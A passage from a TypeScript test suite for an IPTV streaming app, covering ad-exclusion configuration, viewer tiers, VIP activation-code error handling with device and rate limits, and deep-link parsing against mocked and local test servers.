    plan: 'reward1h',
    network: 'monetag',
    exp: Math.floor(futureExpMs / 1000),
  });
  const rewardTier = resolveRequestTierFromRequest(makeMockReq({ authorization: `Bearer ${validRewTok}`, 'x-device-id': testDev }));
  assert.equal(rewardTier.tier, 'reward');

  const vipTier = resolveRequestTierFromRequest(makeMockReq({ authorization: `Bearer ${activeVipToken}`, 'x-device-id': TEST_DEVICE }));
  assert.equal(vipTier.tier, 'vip');

  // Verify server.ts enforces URL stripping & tier checks on /api/channels and /api/all-channels
  const serverSrc = fs.readFileSync(path.join(process.cwd(), 'server.ts'), 'utf8');
  assert.ok(serverSrc.includes('resolveRequestTierFromRequest(req)'));
  assert.ok(serverSrc.includes('canTierAccessChannelUrl(resolvedTier.tier, ch, rewardUnlocksVip)'));
  assert.ok(serverSrc.includes('redactLockedChannelFields'));
  assert.ok(serverSrc.includes('delete copy.backupUrls'));
  assert.equal(
    /cookieHeader\.includes\(['"]mrs_vip_active=1['"]\)|req\.headers\.cookie.*mrs_vip_active=1/.test(serverSrc),
    false,
    'server.ts must not trust spoofable mrs_vip_active=1 cookie'
  );

  // 4. Verify React UX rules & required copy in DailyAdGateModal, AdBannerUnit, App.tsx, and adSystem.ts
  const gateModalSrc = fs.readFileSync(path.join(process.cwd(), 'src/components/DailyAdGateModal.tsx'), 'utf8');
  assert.ok(gateModalSrc.includes('Ad, about 10-15 seconds'));
  assert.ok(gateModalSrc.includes("Watch one short ad to unlock today&apos;s free TV. Ads keep M R S TV free."));
  assert.ok(gateModalSrc.includes('Ad 1 of 1'));
  assert.ok(gateModalSrc.includes('isDataSaverActive') && gateModalSrc.includes('saveData'));
  assert.ok(gateModalSrc.includes('preloadTimeoutMs'));

  const bannerSrc = fs.readFileSync(path.join(process.cwd(), 'src/components/AdBannerUnit.tsx'), 'utf8');
  assert.ok(bannerSrc.includes("userTier === 'daily'"));
  assert.ok(bannerSrc.includes("placement === 'home-top'"));

  const appSrc = fs.readFileSync(path.join(process.cwd(), 'src/App.tsx'), 'utf8');
  assert.ok(appSrc.includes('buildAuthAndDailyHeaders'));
  assert.ok(appSrc.includes('Free access = one short ad per day. VIP removes ads.'));

  const adSysSrc = fs.readFileSync(path.join(process.cwd(), 'src/lib/adSystem.ts'), 'utf8');
  assert.ok(adSysSrc.includes('VIP free: ${Math.max(1, remainingMinutes)} min left'));

  const adminSrc = fs.readFileSync(path.join(process.cwd(), 'src/components/AdminDashboardView.tsx'), 'utf8');
  assert.ok(adminSrc.includes('rewardedSnippetInput') && adminSrc.includes('Save Snippet'));

  const homeSrc = fs.readFileSync(path.join(process.cwd(), 'src/components/Home.tsx'), 'utf8');
  assert.ok(homeSrc.includes('data-match-perks-strip="1"') && homeSrc.includes("userTier === 'daily'"));

  const premiumSrc = fs.readFileSync(path.join(process.cwd(), 'src/components/PremiumModal.tsx'), 'utf8');
  assert.ok(premiumSrc.includes('data-vip-discount-compare="1"') && premiumSrc.includes("upgradeContext = 'default'"));
});

test('57. Ad exclusions are decoupled from ad-manager.js & HourlyAdReminderOverlay and customizable via MRS_ADS_CONFIG', async () => {
  // 1. Verify no hardcoded checkout/activate/account/support/legal arrays remain in ad-manager.js or HourlyAdReminderOverlay.tsx
  assert.equal(
    /['"]checkout['"]\s*,\s*['"]activate['"]/.test(adManagerSource),
    false,
    'ad-manager.js must not contain hardcoded excluded view/page lists'
  );
  const hourlyOverlaySrc = fs.readFileSync(
    path.join(process.cwd(), 'src/components/HourlyAdReminderOverlay.tsx'),
    'utf8'
  );
  assert.equal(
    /['"]checkout['"]\s*,\s*['"]activate['"]/.test(hourlyOverlaySrc),
    false,
    'HourlyAdReminderOverlay.tsx must not contain hardcoded excluded view lists'
  );
  assert.ok(hourlyOverlaySrc.includes('isAdExcludedContext'));

  // 2. Load public/ads.config.js and verify default exclusions live in MRS_ADS_CONFIG
  const cfgSandbox: any = { console };
  cfgSandbox.window = cfgSandbox;
  vm.runInNewContext(fs.readFileSync(path.join(process.cwd(), 'public', 'ads.config.js'), 'utf8'), cfgSandbox, {
    filename: 'ads.config.js',
  });
  assert.deepEqual(Array.from(cfgSandbox.MRS_ADS_CONFIG.excludedViews), ['checkout', 'activate', 'account', 'support', 'legal']);
  assert.deepEqual(Array.from(cfgSandbox.MRS_ADS_CONFIG.excludedPages), ['/checkout', '/activate', '/account', '/support', '/legal']);
  assert.equal(cfgSandbox.MRS_ADS_CONFIG.exclusions.modalOpen, true);
  assert.equal(cfgSandbox.MRS_ADS_CONFIG.exclusions.playerActive, true);

  // 3. Verify ad-manager.js defaults to empty exclusion arrays when MRS_ADS_CONFIG omits exclusions
  const makeMgrSandbox = (opts: {
    config?: any;
    pathname?: string;
    hash?: string;
    search?: string;
    viewAttr?: string;
    modalOpenAttr?: string;
    playerActiveAttr?: string;
    selectorMatch?: string | null;
  }) => {
    const store = new Map<string, string>();
    const listeners: Record<string, Array<(e?: any) => void>> = {};
    const domAttrs: Record<string, string> = {
      'data-mrs-view': opts.viewAttr ?? '',
      'data-mrs-modal-open': opts.modalOpenAttr ?? '0',
      'data-mrs-player-active': opts.playerActiveAttr ?? '0',
    };
    let stickyElement: any = null;
    const sb: any = {
      console, Date, Math, JSON, Number, String, Array, Object, Boolean, RegExp, decodeURIComponent,
      setTimeout: () => 1,
      clearTimeout: () => {},
      CustomEvent: class CustomEvent {
        type: string;
        detail: any;
        constructor(t: string, o?: any) {
          this.type = t;
          this.detail = o?.detail;
        }
      },
      addEventListener: (ev: string, fn: (e?: any) => void) => {
        (listeners[ev] = listeners[ev] || []).push(fn);
      },
      dispatchEvent: (ev: any) => {
        (listeners[ev.type] || []).forEach((fn) => fn(ev));
        return true;
      },
      location: {
        pathname: opts.pathname ?? '/',
        hash: opts.hash ?? '',
        search: opts.search ?? '',
      },
      navigator: { userAgent: 'Mozilla/5.0 Chrome/120.0.0.0', language: 'en-US' },
      innerWidth: 390,
      localStorage: {
        getItem: (k: string) => (store.has(k) ? store.get(k)! : null),
        setItem: (k: string, v: string) => store.set(k, String(v)),
        removeItem: (k: string) => store.delete(k),
      },
      sessionStorage: {
        getItem: () => null,
        setItem: () => {},
      },
      fetch: async () => ({ ok: true, status: 200, json: async () => ({ ok: true, data: {} }) }),
      MRS_ADS: {
        state: () => 'free',
        tier: () => 'none',
        _trackLoadedScript: () => {},
      },
      MRS_ADS_CONFIG: opts.config,
      document: {
        readyState: 'complete',
        documentElement: {
          getAttribute: (k: string) => domAttrs[k] ?? null,
          setAttribute: (k: string, v: string) => {
            domAttrs[k] = String(v);
          },
        },
        body: {
          appendChild: (el: any) => {
            if (el?.id === 'mrs-sticky-mobile-ad') {
              stickyElement = {
                ...el,
                parentNode: {
                  removeChild: () => {
                    stickyElement = null;
                  },
                },
              };
            }
            return el;
          },
        },
        head: { appendChild: (el: any) => el },
        getElementById: (id: string) => (id === 'mrs-sticky-mobile-ad' ? stickyElement : null),
        createElement: (tag: string) => ({
          tagName: tag.toUpperCase(),
          style: {},
          setAttribute: () => {},
          appendChild: () => {},
          addEventListener: () => {},
        }),
        querySelector: (sel: string) => (opts.selectorMatch && sel === opts.selectorMatch ? { id: 'matched' } : null),
        querySelectorAll: () => [],
        addEventListener: () => {},
      },
    };
    sb.window = sb;
    vm.runInNewContext(adManagerSource, sb, { filename: 'ad-manager.js' });
    return { sb, domAttrs, listeners, getSticky: () => stickyElement };
  };

  // Without MRS_ADS_CONFIG exclusions, /checkout and view="checkout" are NOT hardcoded/excluded
  const bareMgr = makeMgrSandbox({
    config: { apiBaseUrl: '' },
    pathname: '/checkout',
    viewAttr: 'checkout',
  });
  assert.equal(bareMgr.sb.MRS_ADS_IS_EXCLUDED(), false);
  assert.deepEqual(Array.from(bareMgr.sb.MRS_ADS_GET_EXCLUSIONS().views), []);
  assert.deepEqual(Array.from(bareMgr.sb.MRS_ADS_GET_EXCLUSIONS().pages), []);

  // With custom MRS_ADS_CONFIG exclusions (views, pages, wildcards, hashes, queryParams, selectors, modalOpen)
  const customCfg = {
    apiBaseUrl: '',
    excludedViews: ['vip-lobby', 'category:*'],
    excludedPages: ['/billing', '/studio/*'],
    excludedHashes: ['promo-off', '#private/*'],
    excludedQueryParams: ['noAds', 'embed=1', 'mode=kiosk*'],
    excludedSelectors: ['[data-hide-ads="1"]'],
    exclusions: {
      modalOpen: false,
      playerActive: false,
    },
  };

  // View exact, sub-view, hash segment, and wildcard matching (without sibling false positives)
  assert.equal(makeMgrSandbox({ config: customCfg, viewAttr: 'vip-lobby' }).sb.MRS_ADS_IS_EXCLUDED(), true);
  assert.equal(makeMgrSandbox({ config: customCfg, viewAttr: 'category:Sports' }).sb.MRS_ADS_IS_EXCLUDED(), true);
  assert.equal(makeMgrSandbox({ config: customCfg, hash: '#/vip-lobby/step2' }).sb.MRS_ADS_IS_EXCLUDED(), true);
  assert.equal(makeMgrSandbox({ config: customCfg, hash: '#vip-lobby-extra' }).sb.MRS_ADS_IS_EXCLUDED(), false);
  assert.equal(makeMgrSandbox({ config: customCfg, viewAttr: 'home' }).sb.MRS_ADS_IS_EXCLUDED(), false);

  // Page segment prefix vs non-matching sibling path (/billing vs /billing-faq)
  assert.equal(makeMgrSandbox({ config: customCfg, pathname: '/billing' }).sb.MRS_ADS_IS_EXCLUDED(), true);
  assert.equal(makeMgrSandbox({ config: customCfg, pathname: '/billing/invoice' }).sb.MRS_ADS_IS_EXCLUDED(), true);
  assert.equal(makeMgrSandbox({ config: customCfg, pathname: '/billing-faq' }).sb.MRS_ADS_IS_EXCLUDED(), false);
  assert.equal(makeMgrSandbox({ config: customCfg, pathname: '/studio/camellia/live' }).sb.MRS_ADS_IS_EXCLUDED(), true);

  // Hash, query param, and selector exclusions
  assert.equal(makeMgrSandbox({ config: customCfg, hash: '#/private/room1' }).sb.MRS_ADS_IS_EXCLUDED(), true);
  assert.equal(makeMgrSandbox({ config: customCfg, search: '?channel=1&noAds=0' }).sb.MRS_ADS_IS_EXCLUDED(), true);
  assert.equal(makeMgrSandbox({ config: customCfg, search: '?embed=1' }).sb.MRS_ADS_IS_EXCLUDED(), true);
  assert.equal(makeMgrSandbox({ config: customCfg, search: '?mode=kiosk-tv' }).sb.MRS_ADS_IS_EXCLUDED(), true);
  assert.equal(makeMgrSandbox({ config: customCfg, search: '?embed=0' }).sb.MRS_ADS_IS_EXCLUDED(), false);
  assert.equal(
    makeMgrSandbox({ config: customCfg, selectorMatch: '[data-hide-ads="1"]' }).sb.MRS_ADS_IS_EXCLUDED(),
    true
  );

  // Nested MRS_ADS_CONFIG.exclusions.{views,pages} overrides & modalOpen=false respected
  const nestedMgr = makeMgrSandbox({
    config: {
      apiBaseUrl: '',
      excludedViews: ['legacy-only'],
      exclusions: {
        views: ['partner-wall'],
        pages: ['/partner'],
        modalOpen: false,
      },
    },
    viewAttr: 'legacy-only',
    modalOpenAttr: '1',
  });
  assert.equal(nestedMgr.sb.MRS_ADS_IS_EXCLUDED(), false);
  assert.equal(nestedMgr.sb.MRS_ADS_IS_EXCLUDED({ view: 'partner-wall' }), true);
  assert.equal(nestedMgr.sb.MRS_ADS_IS_EXCLUDED({ path: '/partner/offer' }), true);

  // 4. Verify React TS helper parity (getAdExclusionsConfig & isAdExcludedContext in src/lib/adSystem.ts)
  const prevWin = (globalThis as any).window;
  const prevDoc = (globalThis as any).document;
  try {
    (globalThis as any).window = {
      MRS_ADS_CONFIG: customCfg,
      location: { pathname: '/channels', hash: '', search: '' },
    };
    (globalThis as any).document = {
      documentElement: { getAttribute: (k: string) => (k === 'data-mrs-view' ? 'home' : null) },
      querySelector: () => null,
    };
    const { getAdExclusionsConfig, isAdExcludedContext } = await import('../src/lib/adSystem.js');
    const resolved = getAdExclusionsConfig();
    assert.deepEqual(resolved.views, ['vip-lobby', 'category:*']);
    assert.deepEqual(resolved.pages, ['/billing', '/studio/*']);
    assert.equal(resolved.modalOpen, false);
    assert.equal(resolved.playerActive, false);

    assert.equal(isAdExcludedContext(), false);
    assert.equal(isAdExcludedContext({ view: 'category:Cricket' }), true);
    assert.equal(isAdExcludedContext({ path: '/studio/panel' }), true);
    assert.equal(isAdExcludedContext({ search: '?mode=kiosk-hotel' }), true);
  } finally {
    if (prevWin === undefined) delete (globalThis as any).window;
    else (globalThis as any).window = prevWin;
    if (prevDoc === undefined) delete (globalThis as any).document;
    else (globalThis as any).document = prevDoc;
  }
});

test('58. Expanded ActivateCodeResult metadata, structured redemption error mapping, and PremiumModal initialTab support', async () => {
  const { activateAdFreeCode } = await import('../src/lib/codes.js');

  const prevFetch = (globalThis as any).fetch;
  const prevLs = (globalThis as any).localStorage;
  const prevSs = (globalThis as any).sessionStorage;
  const ls = new Map<string, string>();
  const ss = new Map<string, string>();

  try {
    (globalThis as any).localStorage = {
      getItem: (k: string) => (ls.has(k) ? ls.get(k)! : null),
      setItem: (k: string, v: string) => ls.set(k, String(v)),
      removeItem: (k: string) => ls.delete(k),
    };
    (globalThis as any).sessionStorage = {
      getItem: (k: string) => (ss.has(k) ? ss.get(k)! : null),
      setItem: (k: string, v: string) => ss.set(k, String(v)),
      removeItem: (k: string) => ss.delete(k),
    };

    // 1. Invalid format returns structured 'invalid_format' status without network call
    const badFormat = await activateAdFreeCode('BAD-CODE');
    assert.equal(badFormat.success, false);
    assert.equal(badFormat.activationStatus, 'invalid_format');
    assert.equal(badFormat.errorCode, 'INVALID_FORMAT');

    // 2. Successful /api/activate response populates full plan, expiry, and device metadata
    const futureExpiry = new Date(Date.now() + 180 * 86_400_000).toISOString();
    const activatedAt = new Date().toISOString();
    (globalThis as any).fetch = async () => ({
      ok: true,
      status: 200,
      json: async () => ({
        ok: true,
        extended: true,
        plan: '6m',
        planLabel: '6 Months',
        months: 6,
        durationDays: 180,
        daysRemaining: 180,
        activatedAt,
        expiresAt: futureExpiry,
        deviceLimit: 2,
        devices: [
          { deviceHash: 'aaa111', label: 'Living Room TV', lastSeen: activatedAt, isCurrent: true },
        ],
        email: 'vip@example.com',
        token: 'signed-vip-token',
      }),
    });

    const okRes = await activateAdFreeCode('MRS-6M-AB23-CD45-EF67', 'vip@example.com');
    assert.equal(okRes.success, true);
    assert.equal(okRes.activationStatus, 'extended');
    assert.equal(okRes.extended, true);
    assert.equal(okRes.plan, '6m');
    assert.equal(okRes.planLabel, '6 Months');
    assert.equal(okRes.durationMonths, 6);
    assert.equal(okRes.durationDays, 180);
    assert.equal(okRes.daysRemaining, 180);
    assert.equal(okRes.activatedAt, activatedAt);
    assert.equal(okRes.expiresAt, futureExpiry);
    assert.ok(okRes.expiresAtFormatted && okRes.expiresAtFormatted.length > 0);
    assert.equal(okRes.deviceLimit, 2);
    assert.equal(okRes.devicesCount, 1);
    assert.equal(okRes.devices?.length, 1);
    assert.equal(okRes.email, 'vip@example.com');

    // 3. Rate-limited server failure returns 'rate_limited' + retryAfterSeconds
    (globalThis as any).fetch = async () => ({
      ok: false,
      status: 429,
      json: async () => ({
        ok: false,
        error: {
          code: 'TOO_MANY_ATTEMPTS',
          message: 'Too many failed code attempts. Try again in 45s.',
        },
      }),
    });
    const lockRes = await activateAdFreeCode('MRS-1M-AB23-CD45-EF67');
    assert.equal(lockRes.success, false);
    assert.equal(lockRes.activationStatus, 'rate_limited');
    assert.equal(lockRes.status, 429);
    assert.equal(lockRes.retryAfterSeconds, 45);

    // 4. Device limit failure maps to 'device_limit'
    (globalThis as any).fetch = async () => ({
      ok: false,
      status: 409,
      json: async () => ({
        ok: false,
        error: {
          code: 'DEVICE_LIMIT',
          message: 'Device limit (2) reached for this VIP Pass.',
        },
      }),
    });
    const devLimitRes = await activateAdFreeCode('MRS-1M-AB23-CD45-EF67');
    assert.equal(devLimitRes.success, false);
    assert.equal(devLimitRes.activationStatus, 'device_limit');
    assert.equal(devLimitRes.status, 409);

    // 5. Verify PremiumModal initialTab wiring & structured error UI in source
    const premiumSrc = fs.readFileSync(path.join(process.cwd(), 'src/components/PremiumModal.tsx'), 'utf8');
    const appSrc = fs.readFileSync(path.join(process.cwd(), 'src/App.tsx'), 'utf8');
    assert.ok(premiumSrc.includes('initialTab?: PremiumModalTab'));
    assert.ok(premiumSrc.includes('getStructuredRedeemErrorMeta'));
    assert.ok(premiumSrc.includes('redeemResult.daysRemaining'));
    assert.ok(premiumSrc.includes('redeemResult.expiresAtFormatted'));
    assert.ok(appSrc.includes('initialTab={premiumInitialTab}'));
  } finally {
    if (prevFetch === undefined) delete (globalThis as any).fetch;
    else (globalThis as any).fetch = prevFetch;
    if (prevLs === undefined) delete (globalThis as any).localStorage;
    else (globalThis as any).localStorage = prevLs;
    if (prevSs === undefined) delete (globalThis as any).sessionStorage;
    else (globalThis as any).sessionStorage = prevSs;
  }
});

test('59. Detailed activation error mapping (device limits, expired codes, rate limits + Retry-After) and PremiumModal deep-linking', async () => {
  const {
    activateAdFreeCode,
    buildActivateCodeErrorDetails,
    parseVipDeepLink,
  } = await import('../src/lib/codes.js');

  // 1. Verify parseVipDeepLink across query params & hash fragments
  assert.deepEqual(parseVipDeepLink('', ''), { shouldOpen: false, tab: 'packages' });
  assert.deepEqual(parseVipDeepLink('?vipTab=redeem', ''), {
    shouldOpen: true,
    tab: 'redeem',
  });
  assert.deepEqual(parseVipDeepLink('?vip=perks', ''), {
    shouldOpen: true,
    tab: 'perks',
  });
  assert.deepEqual(parseVipDeepLink('?modal=vip&tab=activate', ''), {
    shouldOpen: true,
    tab: 'redeem',
  });
  assert.deepEqual(parseVipDeepLink('?code=MRS-6M-AB23-CD45-EF67&months=6', ''), {
    shouldOpen: true,
    tab: 'redeem',
    code: 'MRS-6M-AB23-CD45-EF67',
    months: 6,
  });
  assert.deepEqual(parseVipDeepLink('', '#vip-redeem'), {
    shouldOpen: true,
    tab: 'redeem',
  });
  assert.deepEqual(parseVipDeepLink('', '#vip/perks'), {
    shouldOpen: true,
    tab: 'perks',
  });
  assert.deepEqual(parseVipDeepLink('', '#vip'), {
    shouldOpen: true,
    tab: 'packages',
  });

  // 2. Verify buildActivateCodeErrorDetails helper
  const expiredDetails = buildActivateCodeErrorDetails({
    activationStatus: 'expired',
    status: 410,
    expiredAt: '2026-01-15T12:00:00.000Z',
    plan: '6m',
    planLabel: '6 Months',
  });
  assert.equal(expiredDetails.category, 'expired');
  assert.equal(expiredDetails.suggestedAction, 'buy_vip');
  assert.equal(expiredDetails.planLabel, '6 Months');
  assert.ok(expiredDetails.expiredAtFormatted);
  assert.ok(expiredDetails.hint.includes('6 Months'));

  const devDetails = buildActivateCodeErrorDetails({
    activationStatus: 'device_limit',
    status: 409,
    deviceLimit: 2,
    devicesCount: 2,
  });
  assert.equal(devDetails.category, 'device_limit');
  assert.equal(devDetails.suggestedAction, 'manage_devices');
  assert.equal(devDetails.title, '2-Device Limit Reached');

  const rateDetails = buildActivateCodeErrorDetails({
    activationStatus: 'rate_limited',
    status: 429,
    retryAfterSeconds: 75,
  });
  assert.equal(rateDetails.category, 'rate_limited');
  assert.equal(rateDetails.suggestedAction, 'wait_cooldown');
  assert.ok(rateDetails.hint.includes('75s'));

  // 3. Verify activateAdFreeCode parses Retry-After headers, expiredAt, plan, deviceLimit & devicesCount
  const prevFetch = (globalThis as any).fetch;
  const prevLs = (globalThis as any).localStorage;
  const prevSs = (globalThis as any).sessionStorage;
  const ls = new Map<string, string>();
  const ss = new Map<string, string>();

  try {
    (globalThis as any).localStorage = {
      getItem: (k: string) => (ls.has(k) ? ls.get(k)! : null),
      setItem: (k: string, v: string) => ls.set(k, String(v)),
      removeItem: (k: string) => ls.delete(k),
    };
    (globalThis as any).sessionStorage = {
      getItem: (k: string) => (ss.has(k) ? ss.get(k)! : null),
      setItem: (k: string, v: string) => ss.set(k, String(v)),
      removeItem: (k: string) => ss.delete(k),
    };

    (globalThis as any).fetch = async () => ({
      ok: false,
      status: 410,
      headers: new Headers(),
      json: async () => ({
        ok: false,
        error: {
          code: 'EXPIRED',
          friendlyCode: 'EXPIRED',
          message: 'Activation code has expired.',
          expiredAt: '2026-01-15T12:00:00.000Z',
          plan: '6m',
          planLabel: '6 Months',
        },
      }),
    });
    const expRes = await activateAdFreeCode('MRS-6M-AB23-CD45-EF67');
    assert.equal(expRes.success, false);
    assert.equal(expRes.activationStatus, 'expired');
    assert.equal(expRes.friendlyCode, 'EXPIRED');
    assert.equal(expRes.expiredAt, '2026-01-15T12:00:00.000Z');
    assert.ok(expRes.expiredAtFormatted);
    assert.equal(expRes.planLabel, '6 Months');
    assert.equal(expRes.errorDetails?.category, 'expired');
    assert.equal(expRes.errorDetails?.suggestedAction, 'buy_vip');

    (globalThis as any).fetch = async () => ({
      ok: false,
      status: 409,
      headers: new Headers(),
      json: async () => ({
        ok: false,
        error: {
          code: 'DEVICE_LIMIT',
          friendlyCode: 'DEVICE_LIMIT',
          message: 'Device limit reached.',
          deviceLimit: 2,
          devicesCount: 2,
          plan: '1m',
          planLabel: '1 Month',
        },
      }),
    });
    const devRes = await activateAdFreeCode('MRS-1M-AB23-CD45-EF67');
    assert.equal(devRes.success, false);
    assert.equal(devRes.activationStatus, 'device_limit');
    assert.equal(devRes.deviceLimit, 2);
    assert.equal(devRes.devicesCount, 2);
    assert.equal(devRes.errorDetails?.category, 'device_limit');
    assert.equal(devRes.errorDetails?.deviceLimit, 2);
    assert.equal(devRes.errorDetails?.devicesCount, 2);

    (globalThis as any).fetch = async () => ({
      ok: false,
      status: 429,
      headers: new Headers({ 'Retry-After': '90' }),
      json: async () => ({
        ok: false,
        error: {
          code: 'TOO_MANY_ATTEMPTS',
          friendlyCode: 'RATE_LIMITED',
          message: 'Too many failed code attempts.',
        },
      }),
    });
    const rateRes = await activateAdFreeCode('MRS-1M-AB23-CD45-EF67');
    assert.equal(rateRes.success, false);
    assert.equal(rateRes.activationStatus, 'rate_limited');
    assert.equal(rateRes.retryAfterSeconds, 90);
    assert.equal(rateRes.errorDetails?.category, 'rate_limited');
    assert.equal(rateRes.errorDetails?.retryAfterSeconds, 90);

    // 4. Verify backend & UI wiring
    const redeemSrc = fs.readFileSync(
      path.join(process.cwd(), 'server/mrs-iptv-backend/src/redeem.js'),
      'utf8'
    );
    const backendSrvSrc = fs.readFileSync(
      path.join(process.cwd(), 'server/mrs-iptv-backend/src/server.js'),
      'utf8'
    );
    const premiumSrc = fs.readFileSync(path.join(process.cwd(), 'src/components/PremiumModal.tsx'), 'utf8');
    const appSrc = fs.readFileSync(path.join(process.cwd(), 'src/App.tsx'), 'utf8');
    const tvGateSrc = fs.readFileSync(path.join(process.cwd(), 'src/components/AndroidTvVipGate.tsx'), 'utf8');

    assert.ok(redeemSrc.includes('deviceLimit'));
    assert.ok(redeemSrc.includes('expiredAt'));
    assert.ok(backendSrvSrc.includes("res.set('Retry-After'"));
    assert.ok(backendSrvSrc.includes('retryAfterSeconds'));
    assert.ok(premiumSrc.includes('initialCode?: string'));
    assert.ok(premiumSrc.includes('onTabChange?: (tab: PremiumModalTab) => void'));
    assert.ok(premiumSrc.includes('cooldownSecondsLeft'));
    assert.ok(appSrc.includes('parseVipDeepLink'));
    assert.ok(appSrc.includes('mrs:open-vip-modal'));
    assert.ok(appSrc.includes('initialCode={premiumInitialCode}'));
    assert.ok(tvGateSrc.includes('res.errorDetails'));
  } finally {
    if (prevFetch === undefined) delete (globalThis as any).fetch;
    else (globalThis as any).fetch = prevFetch;
    if (prevLs === undefined) delete (globalThis as any).localStorage;
    else (globalThis as any).localStorage = prevLs;
    if (prevSs === undefined) delete (globalThis as any).sessionStorage;
    else (globalThis as any).sessionStorage = prevSs;
  }
});

test('60. Context-aware activation error metadata (SQLite + paymentRouter), hash/path deep-linking & VIP state transitions', async () => {
  const { parseVipDeepLink } = await import('../src/lib/codes.ts');
  const {
    activateAdFreeCode,
    stripVipDeepLinkFromUrl,
    finalizeVipActivationReload,
    refreshEntitlement,
  } = await import('../src/lib/mrsVip.ts');

  // 1. Extended deep-link parsing (hash-query, hash-subpath, inline hash, pathname + email)
  const hashQueryTarget = parseVipDeepLink(
    '',
    '#vip-redeem?code=MRS-1M-AB23-CD45-EF67&email=vip%40example.com&months=1'
  );
  assert.deepEqual(hashQueryTarget, {
    shouldOpen: true,
    tab: 'redeem',
    code: 'MRS-1M-AB23-CD45-EF67',
    email: 'vip@example.com',
    months: 1,
  });

  const hashSubpathTarget = parseVipDeepLink('', '#redeem/MRS-2M-CD34-EF56-GH78');
  assert.deepEqual(hashSubpathTarget, {
    shouldOpen: true,
    tab: 'redeem',
    code: 'MRS-2M-CD34-EF56-GH78',
  });

  const inlineHashTarget = parseVipDeepLink('', '#code=MRS-6M-XY12-ZA34-BC56');
  assert.deepEqual(inlineHashTarget, {
    shouldOpen: true,
    tab: 'redeem',
    code: 'MRS-6M-XY12-ZA34-BC56',
  });

  const pathnameTarget = parseVipDeepLink('?email=user%40mrs.tv', '', '/redeem/MRS-12M-KL12-MN34-PQ56');
  assert.deepEqual(pathnameTarget, {
    shouldOpen: true,
    tab: 'redeem',
    code: 'MRS-12M-KL12-MN34-PQ56',
    email: 'user@mrs.tv',
  });

  // 2. Real SQLite + Express paymentRouter verification for context-aware error payloads
  const now = new Date().toISOString();
  const pastIso = new Date(Date.now() - 86_400_000).toISOString();
  const validCode = 'MRS-2M-AB23-CD45-EF67';
  const expiredCode = 'MRS-1M-EX23-PQ45-RD67';

  run(
    `INSERT OR REPLACE INTO codes(code, plan, status, issued_at, created_at) VALUES (?, ?, 'issued', ?, ?)`,
    validCode,
    '2m',
    now,
    now
  );
  run(
    `INSERT OR REPLACE INTO codes(code, plan, status, issued_at, activated_at, expires_at, created_at) VALUES (?, ?, 'redeemed', ?, ?, ?, ?)`,
    expiredCode,
    '1m',
    pastIso,
    pastIso,
    pastIso,
    pastIso
  );

  const app = express();
  app.use(express.json());
  app.use('/api', createPaymentRouter());
  const server = http.createServer(app);
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
  const addr = server.address() as any;
  const baseUrl = `http://127.0.0.1:${addr.port}`;

  const prevFetch = (globalThis as any).fetch;
  const prevLs = (globalThis as any).localStorage;
  const prevSs = (globalThis as any).sessionStorage;
  const prevWin = (globalThis as any).window;
  const lsMap = new Map<string, string>();
  const ssMap = new Map<string, string>();

  try {
    // Activate valid 2m code on device A
    const okActRes = await fetch(`${baseUrl}/api/activate`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({
        code: validCode,
        email: 'member@mrstv.example',
        deviceId: 'test_device_alpha_001',
      }),
    });
    assert.equal(okActRes.status, 200);
    const okActData: any = await okActRes.json();
    assert.equal(okActData.ok, true);
    assert.equal(okActData.plan, '2m');

    // Wrong email on already-redeemed code receives ALREADY_USED with plan, planLabel, deviceLimit, devicesCount
    const wrongEmailRes = await fetch(`${baseUrl}/api/activate`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({
        code: validCode,
        email: 'other-person@mrstv.example',
        deviceId: 'test_device_beta_002',
      }),
    });
    assert.equal(wrongEmailRes.status, 409);
    const wrongEmailData: any = await wrongEmailRes.json();
    assert.equal(wrongEmailData.error.code, 'ALREADY_USED');
    assert.equal(wrongEmailData.error.plan, '2m');
    assert.equal(wrongEmailData.error.planLabel, '2 Months');
    assert.equal(wrongEmailData.error.deviceLimit, 2);
    assert.equal(wrongEmailData.error.devicesCount, 1);

    // Same account linking device Beta occupies slot 2/2
    const betaRes = await fetch(`${baseUrl}/api/activate`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({
        code: validCode,
        email: 'member@mrstv.example',
        deviceId: 'test_device_beta_002',
      }),
    });
    assert.equal(betaRes.status, 200);

    // Device Gamma exceeds the 2-device limit -> DEVICE_LIMIT with plan, planLabel, deviceLimit, devicesCount
    const devLimitRes = await fetch(`${baseUrl}/api/activate`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({
        code: validCode,
        email: 'member@mrstv.example',
        deviceId: 'test_device_delta_004',
      }),
    });
    assert.equal(devLimitRes.status, 409);
    const devLimitData: any = await devLimitRes.json();
    assert.equal(devLimitData.error.code, 'DEVICE_LIMIT');
    assert.equal(devLimitData.error.plan, '2m');
    assert.equal(devLimitData.error.planLabel, '2 Months');
    assert.equal(devLimitData.error.deviceLimit, 2);
    assert.equal(devLimitData.error.devicesCount, 2);

    // Expired code returns 410 with expiredAt, plan, planLabel
    const expRes = await fetch(`${baseUrl}/api/activate`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({
        code: expiredCode,
        deviceId: 'test_device_gamma_003',
      }),
    });
    assert.equal(expRes.status, 410);
    const expData: any = await expRes.json();
    assert.equal(expData.error.code, 'EXPIRED');
    assert.equal(expData.error.expiredAt, pastIso);
    assert.equal(expData.error.plan, '1m');
    assert.equal(expData.error.planLabel, '1 Month');

    // 3. Client URL cleanup & VIP transition helpers (in-place extension vs reload)
    const replacedUrls: string[] = [];
    const dispatchedEvents: string[] = [];
    let reloadCount = 0;
    let enterVipCalls: any[] = [];
    let currentHref = 'https://mrstv.example/redeem/MRS-1M-AB23-CD45-EF67?code=MRS-1M-AB23-CD45-EF67&email=vip%40example.com#vip-redeem';

    (globalThis as any).localStorage = {
      getItem: (k: string) => (lsMap.has(k) ? lsMap.get(k)! : null),
      setItem: (k: string, v: string) => lsMap.set(k, String(v)),
      removeItem: (k: string) => lsMap.delete(k),
    };
    (globalThis as any).sessionStorage = {
      getItem: (k: string) => (ssMap.has(k) ? ssMap.get(k)! : null),
      setItem: (k: string, v: string) => ssMap.set(k, String(v)),
      removeItem: (k: string) => ssMap.delete(k),
    };
    (globalThis as any).window = {
      location: {
        get href() { return currentHref; },
        reload: () => { reloadCount += 1; },
      },
      history: {
        state: null,
